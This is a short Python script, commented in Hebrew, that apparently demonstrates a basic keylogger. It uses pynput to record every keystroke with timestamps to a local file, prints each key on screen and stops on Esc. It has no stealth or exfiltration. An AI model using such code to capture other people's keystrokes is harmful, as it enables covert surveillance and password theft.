from pynput.keyboard import Key, Listener
import logging

# --- הגדרות ---
log_dir = ""                 # נשמור את הקובץ בתיקייה הנוכחית
log_file = "keylog.txt"      # שם הקובץ שבו יישמרו הלחיצות

print(f"[*] Keylogger started... saving to '{log_file}'")
print("[*] Press 'Esc' to stop.")

# הגדרת אופן השמירה (לוגים)
# אנחנו מגדירים לו: תשמור כל הודעה עם חותמת זמן (Time) ופורמט ברור
logging.basicConfig(filename=(log_dir + log_file), 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

# הפונקציה שנקראת בכל פעם שיש לחיצה
def on_press(key):
    try:
        # הדפסה למסך (כדי שנראה שזה עובד)
        print(f"Key pressed: {key}")
        
        # שמירה לקובץ
        logging.info(str(key))
        
    except Exception as e:
        print(f"Error: {e}")

# הפונקציה שבודקת מתי לעצור (כשלוחצים Esc)
def on_release(key):
    if key == Key.esc:
        print("\n[!] Stopping Keylogger...")
        return False

# --- המנוע הראשי ---
# הפקודה הזו מפעילה את ההאזנה למקלדת
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()